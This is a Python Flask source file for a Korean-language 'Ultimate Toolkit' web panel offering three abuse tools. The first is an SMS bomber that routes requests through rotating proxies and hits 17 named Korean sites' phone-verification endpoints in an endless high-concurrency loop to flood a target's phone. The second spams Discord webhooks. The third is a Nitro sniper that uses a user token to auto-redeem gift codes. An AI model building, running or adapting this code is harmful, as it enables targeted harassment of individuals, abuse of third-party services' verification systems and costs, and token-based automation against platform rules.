from flask import Flask, request, jsonify, render_template_string
import asyncio
import aiohttp
import random
import re
import os
import threading
import time
from urllib.parse import urlencode

app = Flask(__name__)

GLOBAL_STATE = {
    "sms_running": False,
    "sms_loop": None,
    "sms_task": None,
    "sent": 0,
    "fail": 0,
    "logs": [],
    "nitro_running": False,
    "nitro_loop": None,
    "nitro_task": None,
    "nitro_logs": []
}

HTML = """
<!DOCTYPE html>
<html lang="ko">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Ultimate Toolkit 6767</title>
<style>
@import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;600;700;800&display=swap');
:root{
--bg:#050203; --bg2:#0a0406; --panel:#0f0608; --panel2:#160a0e;
--border:#2a0a12; --border2:#3d0f1a; --text:#f5e6ea; --muted:#a86b78; --dim:#6b3540;
--red:#ff1f3d; --red2:#e11d48; --red3:#b91c1c; --rose:#fb7185;
--green:#22c55e; --amber:#f59e0b;
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%;overflow:hidden;}
body{
font-family:'JetBrains Mono',monospace; color:var(--text); background:#050203;
position:relative; display:flex; padding: 6px; border-radius: 14px;
}
body::before{
content:''; position:absolute; inset:0; border-radius:14px; padding:3px;
background:linear-gradient(135deg, #ff1f3d, #ff6b35, #b91c1c, #e11d48, #ff1f3d);
background-size:300% 300%; animation:borderFlow 4s linear infinite;
-webkit-mask:linear-gradient(#fff 0 0) content-box, linear-gradient(#fff 0 0);
-webkit-mask-composite:xor; mask-composite:exclude; pointer-events:none; z-index:9998;
filter:drop-shadow(0 0 8px rgba(255,31,61,.8)) drop-shadow(0 0 20px rgba(255,31,61,.4));
}
@keyframes borderFlow{0%{background-position:0% 50%}50%{background-position:100% 50%}100%{background-position:0% 50%}}
.app{
flex:1; display:flex; flex-direction:column; background:var(--bg);
border-radius:10px; overflow:hidden; position:relative; z-index:1;
}
.app::after{
content:''; position:absolute; inset:0; pointer-events:none; z-index:9999;
background:repeating-linear-gradient(0deg, rgba(255,31,61,.02) 0px, rgba(255,31,61,.02) 1px, transparent 1px, transparent 3px);
mix-blend-mode:overlay; opacity:.5; border-radius:10px;
}
.app::before{
content:''; position:absolute; inset:0; z-index:0;
background:radial-gradient(circle at 20% 30%, rgba(220,38,38,.15), transparent 45%), radial-gradient(circle at 80% 70%, rgba(185,28,28,.12), transparent 50%), radial-gradient(circle at 50% 100%, rgba(255,31,61,.08), transparent 40%);
background-size:200% 200%; animation:bgFlow 18s ease-in-out infinite; pointer-events:none;
}
@keyframes bgFlow{0%,100%{background-position:0% 50%}50%{background-position:100% 50%}}
.header{
padding:11px 18px; background:rgba(10,4,6,.7); backdrop-filter:blur(14px);
border-bottom:1px solid var(--border); display:flex; align-items:center; justify-content:space-between; flex-shrink:0; z-index:1;
}
.brand{display:flex; align-items:center; gap:10px}
.brand-icon{
width:28px; height:28px; border-radius:7px; background:linear-gradient(135deg,var(--red3),var(--red));
display:grid; place-items:center; font-size:12px; font-weight:800; color:#fff; box-shadow:0 0 20px rgba(255,31,61,.5);
}
.brand h1{font-size:13px; font-weight:700; letter-spacing:-.2px}
.brand span{font-size:10.5px; color:var(--muted); letter-spacing:.3px}
.header-right{display:flex; align-items:center; gap:10px}
.pill{
display:flex; align-items:center; gap:6px; padding:5px 11px; border-radius:999px;
background:var(--panel2); border:1px solid var(--border2); font-size:10.5px; font-weight:600; color:var(--muted); letter-spacing:.5px;
}
.dot{width:6px; height:6px; border-radius:50%; background:var(--dim); transition:all .3s;}
.dot.live{background:var(--red); box-shadow:0 0 10px rgba(255,31,61,1); animation:pulse 1.3s infinite;}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.5;transform:scale(.8)}}

.tabs{display:flex; background:rgba(15,6,8,.8); border-bottom:1px solid var(--border); z-index:1;}
.tab{flex:1; text-align:center; padding:12px; cursor:pointer; font-size:12px; font-weight:700; color:var(--dim); transition:0.2s;}
.tab.active{color:var(--red); border-bottom:2px solid var(--red); text-shadow:0 0 10px rgba(255,31,61,0.5);}

.main{flex:1; display:grid; grid-template-columns:330px 1fr; overflow:hidden; min-height:0; z-index:1;}
.sidebar{background:rgba(10,4,6,.6); backdrop-filter:blur(8px); border-right:1px solid var(--border); padding:14px 12px; overflow-y:auto; display:flex; flex-direction:column; gap:13px;}
.section-title{font-size:9.5px; font-weight:700; letter-spacing:1.8px; text-transform:uppercase; color:var(--red); margin-bottom:7px; display:flex; align-items:center; gap:7px; text-shadow:0 0 10px rgba(255,31,61,.6);}
.section-title::before{content:'>_'; font-size:9px; color:var(--red); animation:blink 1.2s infinite;}
@keyframes blink{0%,49%{opacity:1}50%,100%{opacity:.2}}
.section-title::after{content:''; flex:1; height:1px; background:linear-gradient(90deg,var(--border2),transparent);}
label.field{display:block; margin-bottom:9px}
label.field>span{display:block; font-size:10px; font-weight:500; color:var(--muted); margin-bottom:5px; letter-spacing:.3px;}
input[type=text],input[type=number],textarea{
width:100%; background:rgba(15,6,8,.8); border:1px solid var(--border); color:var(--text); padding:8px 11px; border-radius:6px; font-size:12.5px; font-family:'JetBrains Mono',monospace; outline:none; transition:border-color .15s,box-shadow .15s;
}
input:focus,textarea:focus{border-color:var(--red2); box-shadow:0 0 0 3px rgba(225,29,72,.15),0 0 18px rgba(255,31,61,.12);}
textarea{height:95px; resize:vertical; font-size:10.5px; line-height:1.55}
.grid-2{display:grid; grid-template-columns:1fr 1fr; gap:9px}
.stats{display:grid; grid-template-columns:1fr 1fr 1fr; gap:7px; margin-top:auto;}
.stat{background:rgba(15,6,8,.8); border:1px solid var(--border); border-radius:8px; padding:9px 5px; text-align:center; position:relative; overflow:hidden;}
.stat::before{content:''; position:absolute; top:0; left:0; right:0; height:2px; background:currentColor; opacity:.65;}
.stat .num{font-size:18px; font-weight:700; letter-spacing:-.5px}
.stat .lbl{font-size:9px; color:var(--dim); margin-top:2px; text-transform:uppercase; letter-spacing:.9px;}
.stat.ok{color:var(--green)} .stat.err{color:var(--red)} .stat.tot{color:var(--rose)}
.btns{display:grid; grid-template-columns:1fr 1fr; gap:7px; padding-top:4px;}
button{border:none; border-radius:7px; padding:11px; font-size:12.5px; font-weight:700; font-family:'JetBrains Mono',monospace; cursor:pointer; transition:all .15s; letter-spacing:.5px; position:relative; overflow:hidden;}
button:active{transform:scale(.97)}
button:disabled{opacity:.35; cursor:not-allowed; transform:none}
.btn-start{background:linear-gradient(135deg,var(--red3),var(--red)); color:#fff; box-shadow:0 2px 14px rgba(255,31,61,.4);}
.btn-start:hover:not(:disabled){box-shadow:0 4px 26px rgba(255,31,61,.7); filter:brightness(1.1);}
.btn-stop{background:rgba(15,6,8,.8); color:var(--text); border:1px solid var(--border2);}
.btn-stop:hover:not(:disabled){background:#1c070b; border-color:var(--red); color:var(--red);}
.content{display:flex; flex-direction:column; overflow:hidden; background:rgba(5,2,3,.4);}
.log-bar{padding:8px 16px; border-bottom:1px solid var(--border); display:flex; justify-content:space-between; align-items:center; flex-shrink:0; background:rgba(10,4,6,.4);}
.log-bar span{font-size:10px; font-weight:700; letter-spacing:1.4px; text-transform:uppercase; color:var(--red); text-shadow:0 0 10px rgba(255,31,61,.6);}
.log-bar button{background:none; border:none; color:var(--dim); font-size:10.5px; font-weight:500; padding:4px 8px; border-radius:5px; cursor:pointer; font-family:'JetBrains Mono',monospace;}
.log-bar button:hover{color:var(--muted); background:var(--panel)}
.log{flex:1; overflow-y:auto; padding:12px 16px; font-size:11.5px; line-height:1.7; color:var(--muted); background:rgba(5,2,3,.35);}
.log .ok{color:var(--green); text-shadow:0 0 8px rgba(34,197,94,.4)}
.log .err{color:var(--red); text-shadow:0 0 8px rgba(255,31,61,.5)}
.log .info{color:#94a3b8} .log .warn{color:var(--amber)}
::-webkit-scrollbar{width:4px; height:4px}
::-webkit-scrollbar-track{background:transparent}
::-webkit-scrollbar-thumb{background:var(--border2); border-radius:2px}
::-webkit-scrollbar-thumb:hover{background:var(--red3)}
.hidden{display:none !important;}
</style>
</head>
<body>
<div class="app">
<div class="header">
<div class="brand">
<div class="brand-icon">S</div>
<div>
<h1>Ultimate Toolkit</h1>
<span>6767 all-in-one panel</span>
</div>
</div>
<div class="header-right">
<div class="pill">
<div class="dot" id="dot"></div>
<span id="state-text">대기중</span>
</div>
</div>
</div>

<div class="tabs">
<div class="tab active" onclick="switchTab('sms')">SMS 24/7</div>
<div class="tab" onclick="switchTab('webhook')">Webhook</div>
<div class="tab" onclick="switchTab('nitro')">Nitro Sniper</div>
</div>

<div id="tab-sms" class="main">
<div class="sidebar">
<div>
<div class="section-title">Target</div>
<label class="field"><span>전화번호</span>
<input type="text" id="sms_target" placeholder="01012345678">
</label>
<div class="grid-2">
<label class="field"><span>딜레이 (ms)</span>
<input type="number" id="sms_delay" value="300" min="10">
</label>
<label class="field"><span>스레드</span>
<input type="number" id="sms_threads" value="100" min="1" max="200">
</label>
</div>
</div>
<div>
<div class="section-title">Proxies</div>
<label class="field" style="margin-bottom:0">
<span>user:pass@ip:port</span>
<textarea id="sms_proxies" placeholder="유료 프록시를 여기에 붙여넣으세요"></textarea>
</label>
</div>
<div class="stats">
<div class="stat ok"><div class="num" id="sms_sent">0</div><div class="lbl">성공</div></div>
<div class="stat err"><div class="num" id="sms_fail">0</div><div class="lbl">실패</div></div>
<div class="stat tot"><div class="num" id="sms_total">0</div><div class="lbl">합계</div></div>
</div>
<div class="btns">
<button class="btn-start" id="btn-sms-start" onclick="startSMS()">24시간 시작</button>
<button class="btn-stop" id="btn-sms-stop" onclick="stopSMS()" disabled>중지</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>SMS Live Log</span><button onclick="clearLog('sms')">지우기</button></div>
<div class="log" id="log-sms">대기 중...</div>
</div>
</div>

<div id="tab-webhook" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Webhook Spammer</div>
<label class="field"><span>Webhook URL</span>
<input type="text" id="wh_url" placeholder="https://discord.com/api/webhooks/...">
</label>
<label class="field"><span>메시지 내용</span>
<input type="text" id="wh_msg" value="6767 오일업">
</label>
<label class="field"><span>보낼 횟수</span>
<input type="number" id="wh_count" value="50">
</label>
</div>
<div class="btns">
<button class="btn-start" id="btn-wh-start" onclick="startWH()">스팸 시작</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Webhook Log</span><button onclick="clearLog('wh')">지우기</button></div>
<div class="log" id="log-wh">대기 중...</div>
</div>
</div>

<div id="tab-nitro" class="main hidden">
<div class="sidebar">
<div>
<div class="section-title">Nitro Sniper</div>
<label class="field"><span>Discord Token</span>
<input type="text" id="nitro_token" placeholder="MTE...">
</label>
<label class="field"><span>감시할 채널 ID</span>
<input type="text" id="nitro_channel" placeholder="1234567890">
</label>
</div>
<div class="btns">
<button class="btn-start" id="btn-nitro-start" onclick="startNitro()">스나이퍼 켜기</button>
<button class="btn-stop" id="btn-nitro-stop" onclick="stopNitro()" disabled>끄기</button>
</div>
</div>
<div class="content">
<div class="log-bar"><span>Nitro Log</span><button onclick="clearLog('nitro')">지우기</button></div>
<div class="log" id="log-nitro">대기 중...</div>
</div>
</div>

</div>

<script>
let smsPoll = null;
let nitroPoll = null;

function switchTab(tabId, event) {
    if (event) {
        document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
        event.target.classList.add('active');
    }
    document.querySelectorAll('.main').forEach(m => m.classList.add('hidden'));
    document.getElementById('tab-' + tabId).classList.remove('hidden');
}

function appendLog(boxId, msg) {
    const logEl = document.getElementById('log-' + boxId);
    const line = document.createElement('div');
    if (msg.startsWith('[+]')) line.className = 'ok';
    else if (msg.startsWith('[-]')) line.className = 'err';
    else if (msg.startsWith('[*]')) line.className = 'info';
    else line.className = 'info';
    line.textContent = msg;
    logEl.appendChild(line);
    logEl.scrollTop = logEl.scrollHeight;
}

function clearLog(boxId) {
    document.getElementById('log-' + boxId).innerHTML = '';
}

async function startSMS() {
    const data = {
        phone: document.getElementById('sms_target').value,
        proxies: document.getElementById('sms_proxies').value,
        threads: document.getElementById('sms_threads').value,
        delay: document.getElementById('sms_delay').value
    };
    document.getElementById('log-sms').innerHTML = '';
    appendLog('sms', '[*] 24시간 무한 루프 시작...');

    const res = await fetch('/api/sms/start', {
        method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(data)
    });

    if (res.ok) {
        document.getElementById('btn-sms-start').disabled = true;
        document.getElementById('btn-sms-stop').disabled = false;
        document.getElementById('dot').classList.add('live');
        if (smsPoll) clearInterval(smsPoll);
        smsPoll = setInterval(pollSMS, 1000);
    } else {
        appendLog('sms', '[-] 시작 실패 (프록시 확인)');
    }
}

async function pollSMS() {
    try {
        const res = await fetch('/api/sms/status');
        const data = await res.json();
        document.getElementById('sms_sent').textContent = data.sent;
        document.getElementById('sms_fail').textContent = data.fail;
        document.getElementById('sms_total').textContent = data.sent + data.fail;

        if (data.logs && data.logs.length > 0) {
            data.logs.forEach(msg => appendLog('sms', msg));
        }
        if (!data.running) {
            document.getElementById('btn-sms-start').disabled = false;
            document.getElementById('btn-sms-stop').disabled = true;
            document.getElementById('dot').classList.remove('live');
            clearInterval(smsPoll);
        }
    } catch(e) {}
}

async function stopSMS() {
    await fetch('/api/sms/stop', {method: 'POST'});
    appendLog('sms', '[*] 중지 요청됨...');
}

async function startWH() {
    const data = {
        url: document.getElementById('wh_url').value,
        msg: document.getElementById('wh_msg').value,
        count: document.getElementById('wh_count').value
    };
    document.getElementById('log-wh').innerHTML = '';
    appendLog('wh', '[*] 웹훅 스팸 시작...');

    const res = await fetch('/api/webhook', {
        method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(data)
    });
    const result = await res.json();
    result.logs.forEach(msg => appendLog('wh', msg));
}

async function startNitro() {
    const data = {
        token: document.getElementById('nitro_token').value,
        channel: document.getElementById('nitro_channel').value
    };
    document.getElementById('log-nitro').innerHTML = '';
    appendLog('nitro', '[*] 니트로 스나이퍼 가동...');

    const res = await fetch('/api/nitro/start', {
        method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(data)
    });

    if (res.ok) {
        document.getElementById('btn-nitro-start').disabled = true;
        document.getElementById('btn-nitro-stop').disabled = false;
        if (nitroPoll) clearInterval(nitroPoll);
        nitroPoll = setInterval(pollNitro, 2000);
    } else {
        appendLog('nitro', '[-] 시작 실패');
    }
}

async function pollNitro() {
    try {
        const res = await fetch('/api/nitro/status');
        const data = await res.json();
        if (data.logs && data.logs.length > 0) {
            data.logs.forEach(msg => appendLog('nitro', msg));
        }
        if (!data.running) {
            document.getElementById('btn-nitro-start').disabled = false;
            document.getElementById('btn-nitro-stop').disabled = true;
            clearInterval(nitroPoll);
        }
    } catch(e) {}
}

async function stopNitro() {
    await fetch('/api/nitro/stop', {method: 'POST'});
    appendLog('nitro', '[*] 중지 요청됨...');
}
</script>
</body>
</html>
"""

def split_phone(phone):
    clean = re.sub(r'[^0-9]', '', phone)
    return {
        "plain": clean, "dashed": f"{clean[:3]}-{clean[3:7]}-{clean[7:]}",
        "p1": clean[:3], "p2": clean[3:7], "p3": clean[7:]
    }

ENDPOINTS = [
    {"name": "shopma", "url": "https://www.shopma.net/memjoin/epwsend.asp", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "gub": "pe", "mobEm": "0", "cjumin1": "2011-01-01", "cname": ""}, "success": lambda r, t: r == 200},
    {"name": "idus", "url": "https://www.idus.com/v2/api/aggregator/v1/user/cellphone/authentication", "method": "POST", "type": "json", "payload": lambda p: {"cellphone": p['dashed'], "from_seller": "0", "only_auth": "1", "platform": "web"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.idus.com", "Referer": "https://www.idus.com/"}},
    {"name": "wivismall", "url": "https://www.wivismall.com/customer/certno/send", "method": "POST", "type": "json", "payload": lambda p: {"cellPhnno": p['dashed'], "certnoSendGb": "JOIN", "certType": "MOBILE"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wivismall.com", "Referer": "https://www.wivismall.com/"}},
    {"name": "uglyus", "url": "https://api.uglyus.co.kr/users/send-validation", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://uglyus.co.kr", "Referer": "https://uglyus.co.kr/"}},
    {"name": "boribori", "url": "https://apix.boribori.co.kr/member/auth/nonMem", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['dashed'], "siteCd": "2", "countryCd": "001", "langCd": "001", "deviceCd": "001", "mandM": "b_bori_pc_seo"}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.boribori.co.kr", "Referer": "https://www.boribori.co.kr/"}},
    {"name": "frip", "url": "https://identity.frip.co.kr/validation/phone/request", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 201), "headers": {"Origin": "https://www.frip.co.kr", "Referer": "https://www.frip.co.kr/"}},
    {"name": "mimi", "url": "https://www.miminemarket.com/Mypage/SendSmsTokenNum", "method": "POST", "type": "json", "payload": lambda p: {"sc_type": "6", "sc_htel1": p['p1'], "sc_htel2": p['p2'], "sc_htel3": p['p3']}, "success": lambda r, t: r == 200 and '"result":"ok"' in t},
    {"name": "8dogam", "url": "https://api.8dogam.com/web/verifications/sms", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.8dogam.com", "Referer": "https://www.8dogam.com/"}},
    {"name": "noble", "url": "https://www.nnoble.co.kr/html/_include/send_sms.php", "method": "POST", "type": "form", "payload": lambda p: {"phone": p['dashed'], "type": "join"}, "success": lambda r, t: r == 200},
    {"name": "giftishow", "url": lambda p: f"https://mobilecs.giftishow.co.kr/user/sendAuthNum?user_tel_num={p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200, "headers": {"Referer": "https://www.giftishow.co.kr/", "Origin": "https://www.giftishow.co.kr"}},
    {"name": "wingeat", "url": "https://api.wingeat.com/api/auth/sms/send", "method": "POST", "type": "json", "payload": lambda p: {"phone": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.wingeat.com", "Referer": "https://www.wingeat.com/"}},
    {"name": "oasis", "url": lambda p: f"https://www.oasis.co.kr/join/sendOtp/{p['plain']}", "method": "GET", "type": "none", "payload": lambda p: {}, "success": lambda r, t: r == 200},
    {"name": "motnany", "url": "https://asia-northeast3-motnanymarket.cloudfunctions.net/motnanyApi/auth/phone", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.motnany.com", "Referer": "https://www.motnany.com/"}},
    {"name": "fruitsfamily", "url": "https://web-server.production.fruitsfamily.com/graphql", "method": "POST", "type": "json", "payload": lambda p: {"operationName": "requestIdentificationV2", "query": "query requestIdentificationV2($phone: String!) {\n requestIdentificationV2(phone: $phone)\n}", "variables": {"phone": p['plain']}}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.fruitsfamily.com", "Referer": "https://www.fruitsfamily.com/"}},
    {"name": "lookpin", "url": "https://api.lookpin.co.kr/api/v3/sms-auth", "method": "POST", "type": "json", "payload": lambda p: {"phone_number": p['plain'], "app_hash": None, "country_code": None}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.lookpin.co.kr", "Referer": "https://www.lookpin.co.kr/", "lookpin-app-version": "2.18.18", "lookpin-platform": "Web-Renewal"}},
    {"name": "goobneshop", "url": "https://api.goobneshop.co.kr/api/public/phone/auth/member/send", "method": "POST", "type": "json", "payload": lambda p: {"phoneNumber": p['plain']}, "success": lambda r, t: r == 200, "headers": {"Origin": "https://www.goobneshop.co.kr", "Referer": "https://www.goobneshop.co.kr/"}},
    {"name": "kurly", "url": "https://api.kurly.com/member/proxy/member-main/v1/member/sign-up/send/auth-code", "method": "POST", "type": "json", "payload": lambda p: {"mobileNumber": p['plain']}, "success": lambda r, t: r in (200, 204), "headers": {"Origin": "https://www.kurly.com"}}
]

async def sms_worker(phone, proxies, threads, delay):
    global GLOBAL_STATE
    p = split_phone(phone)
    sem = asyncio.Semaphore(int(threads))
    delay = int(delay) / 1000.0

    async def send_one(session):
        if not GLOBAL_STATE["sms_running"]: return
        async with sem:
            if not GLOBAL_STATE["sms_running"]: return
            proxy_raw = random.choice(proxies)
            proxy = f"http://{proxy_raw}"
            ep = random.choice(ENDPOINTS)
            try:
                headers = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36", "Accept": "application/json, text/plain, */*"}
                if "headers" in ep: headers.update(ep["headers"])
                url = ep["url"](p) if callable(ep["url"]) else ep["url"]
                payload = ep["payload"](p)
                req_type = ep.get("type", "json")
                
                kwargs = {}
                if ep["method"] == "GET":
                    if req_type == "json": kwargs["params"] = payload
                    elif req_type == "form": kwargs["params"] = payload
                else:
                    if req_type == "json":
                        kwargs["json"] = payload
                        headers["Content-Type"] = "application/json"
                    elif req_type == "form":
                        kwargs["data"] = urlencode(payload)
                        headers["Content-Type"] = "application/x-www-form-urlencoded"

                if ep["method"] == "GET":
                    async with session.get(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                        status = r.status; text = (await r.read()).decode('utf-8', errors='ignore')
                else:
                    async with session.post(url, headers=headers, proxy=proxy, timeout=3, **kwargs) as r:
                        status = r.status; text = (await r.read()).decode('utf-8', errors='ignore')

                if ep["success"](status, text):
                    GLOBAL_STATE["sent"] += 1
                    GLOBAL_STATE["logs"].append(f"[+] {ep['name']} 성공")
                else:
                    GLOBAL_STATE["fail"] += 1
                    if status in (403, 429): GLOBAL_STATE["logs"].append(f"[-] {ep['name']} 밴: {status}")
            except Exception:
                GLOBAL_STATE["fail"] += 1

            if len(GLOBAL_STATE["logs"]) > 50: GLOBAL_STATE["logs"] = GLOBAL_STATE["logs"][-50:]
            await asyncio.sleep(delay)

    async with aiohttp.ClientSession() as session:
        tasks = []
        while GLOBAL_STATE["sms_running"]:
            tasks = [t for t in tasks if not t.done()]
            while len(tasks) < int(threads) and GLOBAL_STATE["sms_running"]:
                tasks.append(asyncio.create_task(send_one(session)))
            await asyncio.sleep(0.1)
        for t in tasks: t.cancel()

def run_async_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()

@app.route('/')
def index(): return render_template_string(HTML)

@app.route('/api/sms/start', methods=['POST'])
def sms_start():
    global GLOBAL_STATE
    if GLOBAL_STATE["sms_running"]: return jsonify({"error": "Already running"}), 400
    data = request.json
    proxies = [p.strip() for p in data.get('proxies', '').split('\n') if p.strip()]
    if not proxies: return jsonify({"error": "No proxies"}), 400

    if GLOBAL_STATE["sms_loop"]: GLOBAL_STATE["sms_loop"].call_soon_threadsafe(GLOBAL_STATE["sms_loop"].stop)
    GLOBAL_STATE["sms_running"], GLOBAL_STATE["sent"], GLOBAL_STATE["fail"], GLOBAL_STATE["logs"] = True, 0, 0, []
    new_loop = asyncio.new_event_loop()
    GLOBAL_STATE["sms_loop"] = new_loop
    t = threading.Thread(target=run_async_loop, args=(new_loop,), daemon=True); t.start()
    GLOBAL_STATE["sms_task"] = asyncio.run_coroutine_threadsafe(sms_worker(data['phone'], proxies, data['threads'], data['delay']), new_loop)
    return jsonify({"status": "started"})

@app.route('/api/sms/stop', methods=['POST'])
def sms_stop():
    global GLOBAL_STATE
    GLOBAL_STATE["sms_running"] = False
    if GLOBAL_STATE["sms_loop"]:
        GLOBAL_STATE["sms_loop"].call_soon_threadsafe(GLOBAL_STATE["sms_loop"].stop)
        GLOBAL_STATE["sms_loop"] = None
    return jsonify({"status": "stopped"})

@app.route('/api/sms/status', methods=['GET'])
def sms_status():
    return jsonify({"running": GLOBAL_STATE["sms_running"], "sent": GLOBAL_STATE["sent"], "fail": GLOBAL_STATE["fail"], "logs": GLOBAL_STATE["logs"]})

@app.route('/api/webhook', methods=['POST'])
def webhook():
    data = request.json
    url, msg, count = data.get('url'), data.get('msg', '6767'), int(data.get('count', 10))
    logs = []

    async def run():
        async with aiohttp.ClientSession() as session:
            for i in range(count):
                try:
                    async with session.post(url, json={"content": msg}, timeout=5) as r:
                        if r.status in (200, 204): logs.append(f"[+] {i+1}/{count} OK")
                        elif r.status == 429:
                            wait = (await r.json()).get("retry_after", 1.0)
                            logs.append(f"[!] {i+1} Rate limited. Wait {wait}s")
                            await asyncio.sleep(wait)
                        else: logs.append(f"[-] {i+1} Failed: {r.status}")
                except: logs.append(f"[-] {i+1} Error")
                await asyncio.sleep(0.1)

    asyncio.run(run())
    return jsonify({"logs": logs})

@app.route('/api/nitro/start', methods=['POST'])
def nitro_start():
    global GLOBAL_STATE
    if GLOBAL_STATE.get("nitro_running"): return jsonify({"error": "Already running"}), 400
    data = request.json
    GLOBAL_STATE["nitro_running"], GLOBAL_STATE["nitro_logs"] = True, []

    async def run_nitro():
        token, channel_id = data['token'], data['channel']
        headers = {"Authorization": token, "User-Agent": "Mozilla/5.0"}
        url = f"https://discord.com/api/v9/channels/{channel_id}/messages?limit=10"
        async with aiohttp.ClientSession() as session:
            seen = set()
            for _ in range(100):
                if not GLOBAL_STATE["nitro_running"]: break
                try:
                    async with session.get(url, headers=headers, timeout=5) as r:
                        if r.status == 200:
                            msgs = await r.json()
                            for m in msgs:
                                if m['id'] not in seen:
                                    seen.add(m['id'])
                                    match = re.search(r"(?:discord.gift/|discord.com/gifts/|discordapp.com/gifts/)([A-Za-z0-9_-]{16,24})", m.get('content', ''))
                                    if match:
                                        code = match.group(1)
                                        GLOBAL_STATE["nitro_logs"].append(f"[!] Found gift code: {code}")
                                        claim_url = f"https://discord.com/api/v9/entitlements/gift-codes/{code}/redeem"
                                        async with session.post(claim_url, headers=headers, json={}) as cr:
                                            if cr.status == 200: GLOBAL_STATE["nitro_logs"].append(f"[+] CLAIMED {code}!")
                                            else: GLOBAL_STATE["nitro_logs"].append(f"[-] Failed to claim {code}: {cr.status}")
                except: pass
                await asyncio.sleep(2)

    loop = asyncio.new_event_loop()
    GLOBAL_STATE["nitro_loop"] = loop
    threading.Thread(target=run_async_loop, args=(loop,), daemon=True).start()
    GLOBAL_STATE["nitro_task"] = asyncio.run_coroutine_threadsafe(run_nitro(), loop)
    return jsonify({"status": "started"})

@app.route('/api/nitro/stop', methods=['POST'])
def nitro_stop():
    global GLOBAL_STATE
    GLOBAL_STATE["nitro_running"] = False
    if GLOBAL_STATE.get("nitro_loop"):
        GLOBAL_STATE["nitro_loop"].call_soon_threadsafe(GLOBAL_STATE["nitro_loop"].stop)
        GLOBAL_STATE["nitro_loop"] = None
    return jsonify({"status": "stopped"})

@app.route('/api/nitro/status', methods=['GET'])
def nitro_status():
    return jsonify({"running": GLOBAL_STATE.get("nitro_running", False), "logs": GLOBAL_STATE.get("nitro_logs", [])})

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port, threaded=True)
